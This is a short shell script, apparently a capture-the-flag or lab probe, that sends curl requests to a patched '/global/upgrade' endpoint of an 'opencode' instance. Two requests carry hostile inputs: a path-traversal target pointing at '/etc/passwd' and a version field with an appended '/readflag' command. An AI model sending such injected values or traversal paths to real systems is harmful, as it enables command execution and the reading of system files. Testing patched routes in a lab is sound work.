#!/bin/sh
# Probe the /global/upgrade surface on opencode 1.19.6 (the patched route).
# Runs inside withinst.py, so $HOST and $PORT are set.
U="http://$HOST:$PORT"

echo "== 1. semver filter: path traversal target, JSON"
curl -s -m 20 -o - -w '\n[status %{http_code}]\n' -X POST "$U/global/upgrade" \
  -H 'content-type: application/json' -d '{"target":"../../etc/passwd"}'

echo "== 2. semver filter: shell metachars in target"
curl -s -m 20 -o - -w '\n[status %{http_code}]\n' -X POST "$U/global/upgrade" \
  -H 'content-type: application/json' -d '{"target":"1.19.6; /readflag"}'

echo "== 3. content-type confusion: JSON body sent as text/plain"
curl -s -m 20 -o - -w '\n[status %{http_code}]\n' -X POST "$U/global/upgrade" \
  -H 'content-type: text/plain' -d '{"target":"1.19.6"}'

echo "== 4. valid semver, real upgrade attempt (tests registry egress)"
curl -s -m 40 -o - -w '\n[status %{http_code}]\n' -X POST "$U/global/upgrade" \
  -H 'content-type: application/json' -d '{"target":"1.19.7"}'

echo "== 5. health (control)"
curl -s -m 10 "$U/global/health"; echo
